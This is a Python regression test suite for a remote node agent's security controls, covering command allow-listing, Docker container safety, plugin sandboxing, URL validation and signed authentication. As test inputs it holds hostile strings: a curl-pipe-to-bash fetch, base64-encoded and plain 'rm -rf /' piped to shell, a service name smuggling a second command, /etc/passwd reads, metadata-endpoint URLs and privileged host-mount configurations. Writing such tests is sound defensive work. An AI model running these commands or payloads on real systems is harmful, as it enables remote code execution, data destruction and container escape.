import asyncio
import os
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest.mock import AsyncMock, Mock, patch

import aiohttp

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from utils.auth import authenticate
from utils.dockerManager import DockerManager
from utils.executeUtils import executeUtils
from utils.logger import MAX_LOG_FILE_BYTES, _log_rotation
from utils.plugin_manager import NodePluginBase, _RegisteredPluginAction, _plugin_import_allowed, node_plugin_manager
from utils.shellTaskUtils import shellTaskUtils
from utils.security import (
    SecurityError,
    build_command_argv,
    command_is_allowed,
    validate_http_url,
    validate_loopback_tcp_target,
)
from utils.signUtil import needs_signature
from node_agent.protocol.signing import generate_signature
from node_agent.services.command import CommandService
from node_agent.services.docker import DockerService
from node_agent.services.remote_desktop import RemoteDesktopService
from node_agent.services.terminal import TerminalService
from node_agent.transport.connection_config import NodeConnectionConfig
from node_agent.transport.action_dispatcher import NodeActionDispatcher
from node_agent.transport.multi_channel_client import NodeMultiChannelClient
from node_agent.transport.websocket_client import NodeWebSocketClient


class _FakeResponse:
    status = 200

    def __init__(self, recorder):
        self.recorder = recorder

    async def __aenter__(self):
        return self

    async def __aexit__(self, exc_type, exc, tb):
        return False

    async def json(self):
        return {
            "status": 1,
            "data": {
                "access": "access-token",
                "refresh": "refresh-token",
                "server_name": "test",
            },
        }

    async def text(self):
        return "{}"


class _FakeSession:
    def __init__(self):
        self.payload = None

    def post(self, path, json=None, timeout=None):
        self.payload = json
        return _FakeResponse(self)


class _FakeWebSocket:
    def __init__(self):
        self.messages = []

    async def websocket_send_json(self, data):
        self.messages.append(data)


class AuthRegressionTests(unittest.IsolatedAsyncioTestCase):
    async def test_authenticate_never_sends_plaintext_node_token(self):
        session = _FakeSession()

        _session, ok, access, refresh = await authenticate(
            session,
            "http://server/api/auth/nodeAuth",
            {"node_name": "node-a", "signing_token": "node-secret"},
        )

        self.assertTrue(ok)
        self.assertEqual(access, "access-token")
        self.assertEqual(refresh, "refresh-token")
        self.assertNotIn("node_token", session.payload)
        self.assertNotIn("signing_token", session.payload)
        self.assertIn("timestamp", session.payload)
        self.assertIn("signature", session.payload)


class SigningRegressionTests(unittest.TestCase):
    def test_plugin_uninstall_actions_are_critical(self):
        self.assertTrue(needs_signature("plugin:uninstall"))
        self.assertTrue(needs_signature("plugin:uninstall:result"))


class DockerBuildRegressionTests(unittest.TestCase):
    def test_docker_build_rejects_local_context_and_path_escape(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {"docker_manager": True, "docker_image_manage": True})
        with self.assertRaises(SecurityError):
            service._build_image({
                "context_url": "file:///tmp/context.tar",
                "image": "registry.example.local/sample/pytorch:latest",
            })
        with self.assertRaises(SecurityError):
            service._build_image({
                "context_url": "https://93.184.216.34/context.tar.gz",
                "dockerfile": "../Dockerfile",
                "image": "registry.example.local/sample/pytorch:latest",
            })

    def test_docker_build_result_does_not_echo_registry_login(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {
            "docker_manager": True,
            "docker_image_manage": True,
            "docker_allowed_registries": "registry.example.local",
        })
        calls = []

        def fake_run(command, timeout, label):
            calls.append((command, label))
            if label == "docker push":
                return {"stdout": "registry.example.local/sample/pytorch@sha256:" + ("a" * 64), "stderr": ""}
            return {"stdout": "", "stderr": ""}

        with (
            patch.object(service, "_run_docker_command", side_effect=fake_run),
            patch.object(service, "_docker_login") as docker_login,
        ):
            result = service._build_image({
                "context_url": "https://93.184.216.34/context.tar.gz",
                "dockerfile": "Dockerfile",
                "image": "registry.example.local/sample/pytorch:latest",
                "push": True,
                "registry_login": {
                    "server": "registry.example.local",
                    "username": "build_user",
                    "password": "secret-password",
                },
            })

        docker_login.assert_called_once()
        self.assertNotIn("registry_login", result)
        self.assertNotIn("secret-password", str(result))
        self.assertTrue(result["pushed"])


class ConfigRegressionTests(unittest.TestCase):
    @staticmethod
    def _config_samples() -> dict[str, str]:
        """返回所有可校验的配置文本：已提交的默认模板 + 本地部署配置（若存在）。"""
        from node_agent.cli.commands.config import _DEFAULT_CONFIG_TEMPLATE

        samples = {'_DEFAULT_CONFIG_TEMPLATE': _DEFAULT_CONFIG_TEMPLATE}
        local_config = ROOT / "config.toml"
        if local_config.is_file():
            samples['config.toml'] = local_config.read_text(encoding="utf-8")
        return samples

    def test_sample_config_uses_safe_defaults(self):
        samples = self._config_samples()
        self.assertIn('_DEFAULT_CONFIG_TEMPLATE', samples)
        for sample_name, config_text in samples.items():
            with self.subTest(sample=sample_name):
                self.assertIn('enable_SSL = true', config_text)
                self.assertIn('client_token = ""', config_text)
                for flag in (
                    "execute_command",
                    "connect_terminal",
                    "download_file",
                    "load_plugins",
                    "file_manager",
                    "file_manager_write",
                    "file_manager_delete",
                    "file_manager_chmod",
                    "file_manager_upload",
                    "allow_file_manager_host_path",
                    "docker_manager",
                    "docker_image_manage",
                    "docker_container_manage",
                    "docker_network_manage",
                    "docker_volume_manage",
                    "docker_config_manage",
                ):
                    self.assertIn(f"{flag} = false", config_text)
                self.assertIn('trusted_download_hosts = ""', config_text)
                self.assertNotIn("allow_managed_workspace_private_urls", config_text)
                self.assertNotIn("allow_plugin_private_urls", config_text)
                self.assertNotIn("allow_docker_private_build_context_urls", config_text)

    def test_node_websocket_auth_uses_header_not_url_token(self):
        conn = NodeConnectionConfig(
            ws_base_url="wss://panel.example/ws/node/node_client",
            http_base_url="https://panel.example",
            download_file_url="https://panel.example/api/files/node/download",
            auth_path="https://panel.example/api/auth/nodeAuth",
            auth_data={"node_name": "node-a"},
        )

        self.assertEqual(conn.ws_url(), "wss://panel.example/ws/node/node_client")
        self.assertEqual(conn.ws_headers("access-token"), {
            "Authorization": "Bearer access-token",
            "Origin": "https://panel.example",
        })
        self.assertNotIn("access-token", conn.ws_url())


class NodeUpgradeRegressionTests(unittest.TestCase):
    def test_node_upgrade_rejects_service_name_shell_injection(self):
        from node_agent.transport.action_dispatcher import _parse_node_upgrade

        payload = {
            "request_id": "upgrade-1",
            "version": "1.2.3",
            "install_dir": "/opt/node-client",
            "venv_dir": "/opt/node-client/venv",
            "service_name": "node-client;touch /tmp/pwned",
            "source_url": "https://93.184.216.34/source.tar.gz",
            "source_sha256": "a" * 64,
            "requirements_url": "https://93.184.216.34/requirements.txt",
            "requirements_sha256": "b" * 64,
        }

        with self.assertRaises(ValueError):
            _parse_node_upgrade(payload)

    def test_node_upgrade_accepts_safe_systemd_instance_service_name(self):
        from node_agent.transport.action_dispatcher import _parse_node_upgrade

        parsed = _parse_node_upgrade({
            "request_id": "upgrade-1",
            "version": "1.2.3",
            "install_dir": "/opt/node-client",
            "venv_dir": "/opt/node-client/venv",
            "service_name": "node-client@worker-1",
            "source_url": "https://93.184.216.34/source.tar.gz",
            "source_sha256": "a" * 64,
            "requirements_url": "https://93.184.216.34/requirements.txt",
            "requirements_sha256": "b" * 64,
        })

        self.assertEqual(parsed["service_name"], "node-client@worker-1")

    def test_node_upgrade_private_artifact_requires_trusted_download_host(self):
        from node_agent.transport.action_dispatcher import _parse_node_upgrade

        payload = {
            "request_id": "upgrade-1",
            "version": "1.2.3",
            "source_url": "https://10.20.30.40/source.tar.gz",
            "source_sha256": "a" * 64,
            "requirements_url": "https://10.20.30.40/requirements.txt",
            "requirements_sha256": "b" * 64,
        }
        with self.assertRaises(SecurityError):
            _parse_node_upgrade(payload, config_getter=lambda: {"safe": {"trusted_download_hosts": ""}})

        parsed = _parse_node_upgrade(
            payload,
            config_getter=lambda: {"safe": {"trusted_download_hosts": "10.20.30.40"}},
        )
        self.assertEqual(parsed["source_url"], payload["source_url"])


class ExecuteRegressionTests(unittest.IsolatedAsyncioTestCase):
    def test_command_policy_rejects_shell_expansion_and_pipe_bypass(self):
        self.assertFalse(command_is_allowed("cmd=rm; ${cmd} -rf /")[0])
        self.assertFalse(command_is_allowed("echo hello && whoami")[0])
        self.assertFalse(command_is_allowed("echo hello; whoami")[0])
        self.assertFalse(command_is_allowed("echo hello > /tmp/out")[0])
        self.assertFalse(command_is_allowed("echo cm0gLXJmIC8= | base64 -d | sh")[0])
        self.assertFalse(command_is_allowed("echo rm -rf / | sh")[0])
        self.assertFalse(command_is_allowed("bash -c 'id'")[0])
        self.assertFalse(command_is_allowed("python3 -c 'import os; os.system(\"id\")'")[0])
        self.assertFalse(command_is_allowed("curl http://example.invalid/a.sh | bash")[0])

    def test_command_policy_honors_server_disabled_patterns(self):
        self.assertFalse(command_is_allowed("echo hello && rm -rf /", "rm\\s+-rf")[0])
        self.assertTrue(command_is_allowed("echo hello", "rm\\s+-rf")[0])

    def test_node_commands_use_direct_argv_without_shell_interpreter(self):
        self.assertEqual(build_command_argv("echo hello"), ["echo", "hello"])
        with self.assertRaises(SecurityError):
            build_command_argv("echo hello && whoami")

    async def test_legacy_execute_uses_direct_argv_without_shell_interpreter(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                fake_process = Mock()
                fake_process.poll.return_value = 0
                fake_process.stdout = Mock()
                fake_process.stderr = Mock()
                fake_thread = Mock()
                with (
                    patch("utils.executeUtils.subprocess.Popen", return_value=fake_process) as popen,
                    patch("utils.executeUtils.Thread", return_value=fake_thread),
                    patch("utils.executeUtils.logger"),
                ):
                    service = executeUtils(ws)
                    service.executeShellCommand(
                        "33333333-3333-3333-3333-333333333333",
                        None,
                        "echo hello",
                    )

                args, kwargs = popen.call_args
                self.assertEqual(args[0], ["echo", "hello"])
                self.assertIs(kwargs["shell"], False)
                self.assertNotIn("-c", args[0])
            finally:
                os.chdir(old_cwd)

    async def test_scheduled_task_uses_direct_argv_without_shell_interpreter(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                fake_process = Mock()
                fake_process.poll.return_value = 0
                fake_process.stdout = Mock()
                fake_process.stderr = Mock()
                fake_thread = Mock()
                fake_task = Mock(max_count=0, count=0)
                with (
                    patch("utils.shellTaskUtils.subprocess.Popen", return_value=fake_process) as popen,
                    patch("utils.shellTaskUtils.Thread", return_value=fake_thread),
                    patch("utils.shellTaskUtils.logger"),
                ):
                    service = shellTaskUtils(ws)
                    service._shellTaskUtils__record_path = str(Path(tmpdir) / "record")
                    service._shellTaskUtils__get_task = Mock(return_value=fake_task)
                    service._shellTaskUtils__run_shell(
                        "echo hello",
                        "44444444-4444-4444-4444-444444444444",
                        None,
                    )

                args, kwargs = popen.call_args
                self.assertEqual(args[0], ["echo", "hello"])
                self.assertIs(kwargs["shell"], False)
                self.assertNotIn("-c", args[0])
            finally:
                os.chdir(old_cwd)

    async def test_scheduled_task_rejects_shell_control_operators_before_schedule(self):
        ws = _FakeWebSocket()
        with patch("utils.shellTaskUtils.logger"):
            service = shellTaskUtils(ws, command_policy={"strict": False})
            with patch.object(service._shellTaskUtils__scheduler, "add_job") as add_job:
                result = service.add_task({
                    "uuid": "66666666-6666-6666-6666-666666666666",
                    "name": "blocked command",
                    "type": "interval",
                    "shell": "echo hello && whoami",
                    "time": 5,
                    "exec_count": 1,
                })

        self.assertFalse(result)
        add_job.assert_not_called()

    async def test_command_service_rejects_shell_interpreter_without_spawning_shell(self):
        service = CommandService()
        with patch("asyncio.create_subprocess_shell", new=AsyncMock()) as shell_mock:
            result = await service.execute({"command": "bash -c 'id'"})
        self.assertFalse(result["success"])
        shell_mock.assert_not_called()

    async def test_rejected_command_sends_stop_event_without_process(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                with patch("utils.executeUtils.logger"):
                    service = executeUtils(ws)
                    service.executeShellCommand(
                        "22222222-2222-2222-2222-222222222222",
                        None,
                        "echo rm -rf / | sh",
                    )
                    deadline = time.time() + 2
                    while time.time() < deadline:
                        if any(message["action"] == "execute:stop" for message in ws.messages):
                            break
                        await asyncio.sleep(0.05)
                    service.close()
                stops = [message for message in ws.messages if message["action"] == "execute:stop"]
                self.assertEqual(len(stops), 1)
                self.assertEqual(stops[0]["data"]["code"], -126)
            finally:
                os.chdir(old_cwd)

    async def test_non_strict_policy_still_rejects_shell_control_operators(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                with (
                    patch("utils.executeUtils.subprocess.Popen") as popen,
                    patch("utils.executeUtils.logger"),
                ):
                    service = executeUtils(ws, command_policy={"strict": False})
                    service.executeShellCommand(
                        "55555555-5555-5555-5555-555555555555",
                        None,
                        "echo hello && whoami",
                    )
                    deadline = time.time() + 2
                    while time.time() < deadline:
                        if any(message["action"] == "execute:stop" for message in ws.messages):
                            break
                        await asyncio.sleep(0.05)
                    service.close()
                popen.assert_not_called()
                stops = [message for message in ws.messages if message["action"] == "execute:stop"]
                self.assertEqual(len(stops), 1)
                self.assertEqual(stops[0]["data"]["code"], -126)
            finally:
                os.chdir(old_cwd)

    async def test_large_stderr_does_not_block_stop_event(self):
        old_cwd = os.getcwd()
        with tempfile.TemporaryDirectory() as tmpdir:
            os.chdir(tmpdir)
            try:
                ws = _FakeWebSocket()
                with patch("utils.executeUtils.logger"):
                    service = executeUtils(ws)
                    command = (
                        f"{sys.executable} -c \"import sys;"
                        "sys.stderr.write('x'*200000);"
                        "sys.stderr.flush()\""
                    )

                    service.executeShellCommand("11111111-1111-1111-1111-111111111111", None, command)
                    deadline = time.time() + 8
                    while time.time() < deadline:
                        if any(message["action"] == "execute:stop" for message in ws.messages):
                            break
                        await asyncio.sleep(0.05)

                    service.close()
                self.assertTrue(any(message["action"] == "execute:stop" for message in ws.messages))
            finally:
                os.chdir(old_cwd)


class _ImportEscapePlugin(NodePluginBase):
    plugin_id = "sandbox-test"
    permissions = []

    async def handle_escape(self, payload):
        del payload
        import subprocess  # noqa: F401
        return True


class _OpenEscapePlugin(NodePluginBase):
    plugin_id = "sandbox-open-test"
    permissions = []

    async def handle_escape(self, payload):
        del payload
        with open("/etc/passwd", "r", encoding="utf-8"):
            return True


class PluginSandboxRegressionTests(unittest.IsolatedAsyncioTestCase):
    async def asyncSetUp(self):
        node_plugin_manager._plugins.clear()
        node_plugin_manager._action_map.clear()
        node_plugin_manager._manifests.clear()

    async def asyncTearDown(self):
        node_plugin_manager._plugins.clear()
        node_plugin_manager._action_map.clear()
        node_plugin_manager._manifests.clear()

    async def test_runtime_import_escape_is_blocked(self):
        plugin = _ImportEscapePlugin()
        node_plugin_manager._plugins[plugin.plugin_id] = plugin
        node_plugin_manager._action_map["plugin:sandbox-test:escape"] = _RegisteredPluginAction(
            plugin,
            plugin.handle_escape,
            30,
        )

        ok = await node_plugin_manager.handle_action("plugin:sandbox-test:escape", {})

        self.assertFalse(ok)

    def test_import_allowlist_covers_command_line_splitting(self):
        """命令行拆分属于插件必需的中性能力，宿主必须提供。"""
        self.assertTrue(_plugin_import_allowed("shlex"))
        self.assertTrue(_plugin_import_allowed("shlex.split"))

    def test_import_allowlist_still_rejects_process_and_network_roots(self):
        """扩充白名单不得连带放行进程、网络与动态执行模块。"""
        for name in (
            "subprocess",
            "socket",
            "os",
            "sys",
            "importlib",
            "ctypes",
            "multiprocessing",
            "http.server",
        ):
            self.assertFalse(_plugin_import_allowed(name), name)

    async def test_runtime_open_escape_is_blocked(self):
        plugin = _OpenEscapePlugin()
        node_plugin_manager._plugins[plugin.plugin_id] = plugin
        node_plugin_manager._action_map["plugin:sandbox-open-test:escape"] = _RegisteredPluginAction(
            plugin,
            plugin.handle_escape,
            30,
        )

        ok = await node_plugin_manager.handle_action("plugin:sandbox-open-test:escape", {})

        self.assertFalse(ok)


class NetworkBoundaryRegressionTests(unittest.IsolatedAsyncioTestCase):
    def test_download_url_rejects_metadata_and_loopback_targets(self):
        with self.assertRaises(SecurityError):
            validate_http_url("http://169.254.169.254/latest/meta-data", "download_url")
        with self.assertRaises(SecurityError):
            validate_http_url("http://127.0.0.1:9000/object", "download_url")

    def test_remote_desktop_target_must_be_loopback(self):
        self.assertEqual(validate_loopback_tcp_target("127.0.0.1", 3389), ("127.0.0.1", 3389))
        with self.assertRaises(SecurityError):
            validate_loopback_tcp_target("192.168.1.10", 3389)

    def test_terminal_ssh_target_must_be_loopback(self):
        service = TerminalService()
        with patch("paramiko.SSHClient") as ssh_client:
            self.assertFalse(service._ssh_connect("192.168.1.10", 22, "root", "secret", False))
        ssh_client.assert_not_called()

    async def test_remote_desktop_requires_verify_url(self):
        ws = _FakeWebSocket()
        service = RemoteDesktopService(ws, session=None)
        await service.prepare({
            "session_id": "rdp-1",
            "token": "ticket",
            "node_relay_url": "ws://192.0.2.1/relay",
            "target_host": "127.0.0.1",
            "target_port": 3389,
        })
        self.assertEqual(ws.messages[-1]["action"], "remote_desktop:error")
        self.assertIn("verify_url", ws.messages[-1]["data"]["msg"])

    def test_remote_desktop_verify_and_relay_must_match_configured_origin(self):
        ws = _FakeWebSocket()
        ws._connection = NodeConnectionConfig(
            ws_base_url="ws://93.184.216.34:8080/ws/node/node_client",
            http_base_url="http://93.184.216.34:8080",
            download_file_url="http://93.184.216.34:8080/api/files/node/download",
            auth_path="http://93.184.216.34:8080/api/auth/nodeAuth",
            auth_data={},
        )
        ws.safe_enabled = lambda _key, default=False: default
        service = RemoteDesktopService(ws, session=None)

        self.assertEqual(
            service._validate_trusted_verify_url("http://93.184.216.34:8080/api/remote/verify"),
            "http://93.184.216.34:8080/api/remote/verify",
        )
        self.assertEqual(
            service._validate_trusted_relay_url("ws://93.184.216.34:8080/ws/remote/relay"),
            "ws://93.184.216.34:8080/ws/remote/relay",
        )
        with self.assertRaises(SecurityError):
            service._validate_trusted_verify_url("http://93.184.216.35:8080/api/remote/verify")
        with self.assertRaises(SecurityError):
            service._validate_trusted_relay_url("ws://93.184.216.35:8080/ws/remote/relay")


class DockerBoundaryRegressionTests(unittest.TestCase):
    def test_managed_workload_container_payload_is_not_silently_dropped(self):
        payload = {
            "image": "ubuntu:latest",
            "name": "sm-workload-job-1",
            "env": [{"key": "SM_WORKLOAD_ID", "value": "job-1"}],
            "mounts": [{
                "source": "/var/lib/tenon/workloads/job-1/checkpoints",
                "target": "/workspace/checkpoints",
                "type": "bind",
                "mode": "rw",
            }],
            "memory": 1024 * 1024 * 1024,
            "cpu_limit": 1.5,
            "gpus": "device=0,2",
            "user": "nobody",
            "cap_drop": ["ALL"],
            "security_opt": ["no-new-privileges:true"],
        }
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})

        kwargs = service._container_create_kwargs(payload)

        self.assertEqual(kwargs["environment"]["SM_WORKLOAD_ID"], "job-1")
        self.assertEqual(
            kwargs["volumes"]["/var/lib/tenon/workloads/job-1/checkpoints"]["bind"],
            "/workspace/checkpoints",
        )
        self.assertEqual(kwargs["mem_limit"], 1024 * 1024 * 1024)
        self.assertEqual(kwargs["nano_cpus"], 1_500_000_000)
        self.assertEqual(kwargs["user"], "nobody")
        self.assertEqual(kwargs["cap_drop"], ["ALL"])
        self.assertEqual(kwargs["security_opt"], ["no-new-privileges:true"])
        request = kwargs["device_requests"][0]
        device_ids = request.get("DeviceIDs") if isinstance(request, dict) else getattr(request, "device_ids", None)
        self.assertEqual(device_ids, ["0", "2"])
        with self.assertRaises(SecurityError):
            service._validate_container_safety(kwargs)

        allowed_service = DockerService(
            _FakeWebSocket(),
            safe_config_getter=lambda: {"allow_docker_host_mounts": True},
        )
        allowed_service._validate_container_safety(kwargs)

    def test_legacy_docker_manager_accepts_managed_workload_payload(self):
        payload = {
            "image": "ubuntu:latest",
            "env": [{"key": "SM_WORKLOAD_ID", "value": "job-1"}],
            "mounts": [{
                "source": "/var/lib/tenon/workloads/job-1/checkpoints",
                "target": "/workspace/checkpoints",
                "type": "bind",
            }],
            "memory": 512 * 1024 * 1024,
            "cpu_limit": 2,
            "gpus": "device=1",
            "user": "nobody",
            "cap_drop": ["ALL"],
            "security_opt": ["no-new-privileges:true"],
        }
        manager = DockerManager(_FakeWebSocket(), safe_config_getter=lambda: {})

        kwargs = manager._DockerManager__container_create_kwargs(payload)

        self.assertEqual(kwargs["environment"]["SM_WORKLOAD_ID"], "job-1")
        self.assertEqual(kwargs["mem_limit"], 512 * 1024 * 1024)
        self.assertEqual(kwargs["nano_cpus"], 2_000_000_000)
        self.assertEqual(kwargs["volumes"]["/var/lib/tenon/workloads/job-1/checkpoints"]["bind"], "/workspace/checkpoints")
        self.assertEqual(kwargs["cap_drop"], ["ALL"])

    def test_docker_privileged_and_host_mounts_are_blocked_by_default(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"privileged": True})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"volumes": {"/": {"bind": "/host", "mode": "rw"}}})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"network": "host"})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"pid": "host"})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"security_opt": ["seccomp=unconfined"]})
        with self.assertRaises(SecurityError):
            service._validate_container_safety({"cap_add": ["SYS_ADMIN"]})

    def test_docker_local_volume_driver_opts_are_treated_as_host_mounts(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})
        with self.assertRaises(SecurityError):
            service._validate_compose_safety({
                "services": {"app": {"image": "ubuntu:latest", "volumes": ["hostvol:/host"]}},
                "volumes": {"hostvol": {"driver": "local", "driver_opts": {"type": "none", "o": "bind", "device": "/"}}},
            })

        allowed_service = DockerService(
            _FakeWebSocket(),
            safe_config_getter=lambda: {"allow_docker_host_mounts": True},
        )
        with self.assertRaises(SecurityError):
            allowed_service._validate_compose_safety({
                "services": {"app": {"image": "ubuntu:latest", "volumes": ["hostvol:/host"]}},
                "volumes": {"hostvol": {"driver": "local", "driver_opts": {"type": "none", "o": "bind", "device": "/"}}},
            })

    def test_docker_registry_defaults_to_allowlisted_registries(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})
        service._validate_image_registry("ubuntu:latest")
        with self.assertRaises(SecurityError):
            service._validate_image_registry("quay.io/org/image:latest")

    def test_docker_build_rejects_local_context_and_unsafe_dockerfile(self):
        service = DockerService(_FakeWebSocket(), safe_config_getter=lambda: {})
        with self.assertRaises(SecurityError):
            service._validate_build_context_url("file:///tmp/context.tar")
        with self.assertRaises(SecurityError):
            service._validate_build_context_url("http://127.0.0.1/context.tar")
        with self.assertRaises(SecurityError):
            service._validate_build_context_url("http://169.254.169.254/latest/meta-data")
        with self.assertRaises(SecurityError):
            service._validate_dockerfile_path("../Dockerfile")
        with self.assertRaises(SecurityError):
            service._validate_dockerfile_path("/etc/passwd")
        self.assertEqual(service._validate_build_context_url("https://93.184.216.34/context.tar.gz"), "https://93.184.216.34/context.tar.gz")
        self.assertEqual(service._validate_dockerfile_path("docker/Dockerfile"), "docker/Dockerfile")


class StabilityRegressionTests(unittest.TestCase):
    def test_file_logger_rotates_before_size_limit_is_exceeded(self):
        class _Message:
            def __len__(self):
                return 2

        class _File:
            def tell(self):
                return MAX_LOG_FILE_BYTES - 1

        self.assertTrue(_log_rotation(_Message(), _File()))

    def test_websocket_reconnect_uses_exponential_backoff(self):
        client = NodeWebSocketClient(session=None)
        client._config_getter = lambda: {
            "server": {
                "reconnect_delay": 2,
                "max_reconnect_delay": 5,
            }
        }

        with patch("random.uniform", return_value=1.0):
            self.assertEqual(client._consume_reconnect_delay(), 2)
            self.assertEqual(client._consume_reconnect_delay(), 4)
            self.assertEqual(client._consume_reconnect_delay(), 5)
            self.assertEqual(client._consume_reconnect_delay(), 5)
            client._reset_reconnect_backoff()
            self.assertEqual(client._consume_reconnect_delay(), 2)


class MultiChannelAuthenticationRecoveryTests(unittest.IsolatedAsyncioTestCase):
    """多通道连接必须在节点 JWT 失效后回到统一认证循环。"""

    async def test_control_handshake_403_requests_full_reauthentication(self):
        """403 握手不得继续复用旧 access token 做通道级重连。"""

        class _RejectingContext:
            async def __aenter__(self):
                from multidict import CIMultiDict, CIMultiDictProxy
                from yarl import URL

                url = URL("ws://panel/ws/node/control")
                raise aiohttp.WSServerHandshakeError(
                    aiohttp.RequestInfo(
                        url,
                        "GET",
                        CIMultiDictProxy(CIMultiDict()),
                        url,
                    ),
                    (),
                    status=403,
                    message="Forbidden",
                )

            async def __aexit__(self, exc_type, exc, traceback):
                return False

        class _RejectingSession:
            def ws_connect(self, *_args, **_kwargs):
                return _RejectingContext()

        client = NodeMultiChannelClient(_RejectingSession())
        client._connection = NodeConnectionConfig(
            ws_base_url="ws://panel/ws/node/node_client",
            http_base_url="http://panel",
            download_file_url="http://panel/api/files/node/download",
            auth_path="http://panel/api/auth/nodeAuth",
            auth_data={"node_name": "node-a", "signing_token": "secret"},
        )
        client._access_token = "expired-access-token"
        sleep_calls: list[str] = []

        async def _stop_after_sleep(channel: str) -> None:
            sleep_calls.append(channel)
            client._closing = True

        client._sleep_before_reconnect = _stop_after_sleep

        await client._run_channel("control")

        reauth_required = getattr(client, "_reauth_required", None)
        self.assertIsNotNone(reauth_required)
        self.assertTrue(reauth_required.is_set())
        self.assertEqual(sleep_calls, [])

    async def test_control_auth_rejection_unblocks_channel_startup(self):
        """control 尚未 ready 就触发重认证时，启动协程不得永久等待。"""
        client = NodeMultiChannelClient(session=None)
        client._reauth_required = asyncio.Event()

        async def _reject_channel(_channel: str) -> None:
            client._reauth_required.set()

        client._run_channel = _reject_channel

        await asyncio.wait_for(client._start_all_channels(), timeout=0.2)


class DispatcherStabilityRegressionTests(unittest.IsolatedAsyncioTestCase):
    async def test_handler_exception_does_not_force_reconnect(self):
        async def _boom(payload):
            raise RuntimeError("boom")

        dispatcher = NodeActionDispatcher(client=object())
        dispatcher.actions = {"test:boom": _boom}

        should_continue = await dispatcher.dispatch("test:boom", {}, {"action": "test:boom", "data": {}})

        self.assertTrue(should_continue)

    async def test_execute_stop_dispatches_to_abort_command(self):
        task_uuid = "123e4567-e89b-12d3-a456-426614174000"

        class _ShellExecute:
            def __init__(self):
                self.aborted = []

            def abort_command(self, value):
                self.aborted.append(value)

        class _Services:
            def __init__(self):
                self.shell_execute = _ShellExecute()

        class _Client:
            def __init__(self):
                self.services = _Services()
                self.closed_codes = []

            def safe_enabled(self, key, default=False):
                return key == "execute_command"

            def node_token(self):
                return "test-node-token"

            async def close_current_ws(self, code=None):
                self.closed_codes.append(code)

        client = _Client()
        dispatcher = NodeActionDispatcher(client=client)
        payload = {"task_uuid": task_uuid}

        should_continue = await dispatcher.dispatch(
            "execute:stop",
            payload,
            {
                "action": "execute:stop",
                "data": payload,
                "_sign": generate_signature(client.node_token(), "execute:stop", payload),
            },
        )

        self.assertTrue(should_continue)
        self.assertEqual(client.closed_codes, [])
        self.assertEqual(client.services.shell_execute.aborted, [task_uuid])


if __name__ == "__main__":
    unittest.main()
